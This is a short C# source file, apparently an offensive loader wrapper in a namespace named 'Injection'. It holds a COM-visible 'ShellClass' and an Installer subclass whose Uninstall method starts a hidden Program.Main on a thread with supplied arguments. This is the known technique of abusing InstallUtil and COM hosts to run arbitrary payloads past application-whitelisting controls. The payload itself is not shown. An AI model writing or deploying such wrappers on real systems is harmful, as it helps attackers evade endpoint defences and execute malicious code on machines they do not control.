
using System.Runtime.InteropServices;
using System.Threading;
using System;
using System.Configuration.Install;

namespace Injection
{
    [ComVisible(true)]
    public class ShellClass
    {
        public ShellClass()
        {
            Program program = new Program();
            program.run();
        }
    }
}


public class ThreadRunner
{
    public static void Run(string arguments)
    {

        string [] args = arguments.Split(' ');
        Thread thread = new Thread(() => Injection.Program.Main(args));
        thread.IsBackground = false;
        thread.Start();

    }
}

[System.ComponentModel.RunInstaller(true)]
public class Sample : System.Configuration.Install.Installer
{
    string arguments = null;
    public void initalize()
    {
        if (Context.Parameters.ContainsKey("arguments"))
        {
            arguments = Context.Parameters["arguments"];
        }
    }
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        initalize();    
        ThreadRunner.Run( this.arguments);
    }

    private void LaunchThread()
    {
        initalize();    
        ThreadRunner.Run(this.arguments);
    }
}